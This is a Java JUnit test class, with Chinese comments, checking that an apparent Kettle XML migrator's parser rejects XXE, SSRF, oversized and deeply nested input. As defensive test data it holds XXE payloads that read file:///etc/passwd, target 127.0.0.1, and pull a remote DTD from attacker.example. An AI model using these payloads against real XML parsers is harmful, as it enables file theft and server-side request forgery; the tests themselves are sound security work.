package com.dataark.migrator;

import static org.assertj.core.api.Assertions.assertThat;
import static org.assertj.core.api.Assertions.assertThatThrownBy;

import java.nio.charset.StandardCharsets;
import org.junit.jupiter.api.DisplayName;
import org.junit.jupiter.api.Test;

/**
 * XML 安全测试（AGENTS.md 红线：阻止 XXE）。
 *
 * <p>这些用例故意构造攻击载荷。如果哪天有人「顺手」放宽了解析器配置，这里会立刻红。
 */
class KettleXmlSecurityTest {

    private static byte[] bytes(String text) {
        return text.getBytes(StandardCharsets.UTF_8);
    }

    @Test
    @DisplayName("XXE：引用本地文件的外部实体被拒绝")
    void rejectsExternalEntityFileRead() {
        String payload = """
                <?xml version="1.0" encoding="UTF-8"?>
                <!DOCTYPE transformation [
                  <!ENTITY xxe SYSTEM "file:///etc/passwd">
                ]>
                <transformation><name>&xxe;</name></transformation>
                """;

        assertThatThrownBy(() -> KettleXml.parse(bytes(payload)))
                .isInstanceOf(KettleException.class)
                .hasMessageContaining("DOCTYPE");
    }

    @Test
    @DisplayName("XXE：指向内网地址的外部实体（SSRF 载体）同样被拒")
    void rejectsExternalEntitySsrf() {
        String payload = """
                <?xml version="1.0" encoding="UTF-8"?>
                <!DOCTYPE transformation [
                  <!ENTITY ssrf SYSTEM "http://127.0.0.1:8080/internal">
                ]>
                <transformation><name>&ssrf;</name></transformation>
                """;

        assertThatThrownBy(() -> KettleXml.parse(bytes(payload)))
                .isInstanceOf(KettleException.class)
                .extracting("code").isEqualTo("INSECURE_INPUT");
    }

    @Test
    @DisplayName("XXE：外部参数实体（盲 XXE 常用）也被拒")
    void rejectsParameterEntity() {
        String payload = """
                <?xml version="1.0"?>
                <!DOCTYPE transformation [
                  <!ENTITY % remote SYSTEM "http://attacker.example/evil.dtd">
                  %remote;
                ]>
                <transformation><name>x</name></transformation>
                """;

        assertThatThrownBy(() -> KettleXml.parse(bytes(payload)))
                .isInstanceOf(KettleException.class);
    }

    @Test
    @DisplayName("超过体积上限的 XML 被拒（不进入解析器）")
    void rejectsOversizedXml() {
        byte[] huge = new byte[KettleXml.MAX_XML_BYTES + 1];
        java.util.Arrays.fill(huge, (byte) ' ');

        assertThatThrownBy(() -> KettleXml.parse(huge))
                .isInstanceOf(KettleException.class)
                .extracting("code").isEqualTo("TOO_LARGE");
    }

    @Test
    @DisplayName("嵌套过深的 XML 被拒（结构炸弹）")
    void rejectsDeepNesting() {
        StringBuilder xml = new StringBuilder("<transformation>");
        for (int i = 0; i < KettleXml.MAX_DEPTH + 5; i++) {
            xml.append("<a>");
        }
        for (int i = 0; i < KettleXml.MAX_DEPTH + 5; i++) {
            xml.append("</a>");
        }
        xml.append("</transformation>");
        String payload = xml.toString();

        assertThatThrownBy(() -> KettleXml.parse(bytes(payload)))
                .isInstanceOf(KettleException.class)
                .extracting("code").isEqualTo("TOO_LARGE");
    }

    @Test
    @DisplayName("内容是 HTML/非法 XML 时给可读错误，不抛解析器内部异常")
    void reportsMalformedXml() {
        assertThatThrownBy(() -> KettleXml.parse(bytes("<html><body>not a ktr")))
                .isInstanceOf(KettleException.class)
                .extracting("code").isEqualTo("MALFORMED_XML");
    }

    @Test
    @DisplayName("正常 KTR 可以解析（安全配置没有误伤合法文件）")
    void parsesValidTransformation() {
        String payload = """
                <?xml version="1.0" encoding="UTF-8"?>
                <transformation>
                  <name>demo</name>
                  <description>ok</description>
                  <steps><step><name>in</name><type>TableInput</type></step></steps>
                </transformation>
                """;

        assertThat(KettleXml.parse(bytes(payload)).getDocumentElement().getTagName())
                .isEqualTo("transformation");
    }
}
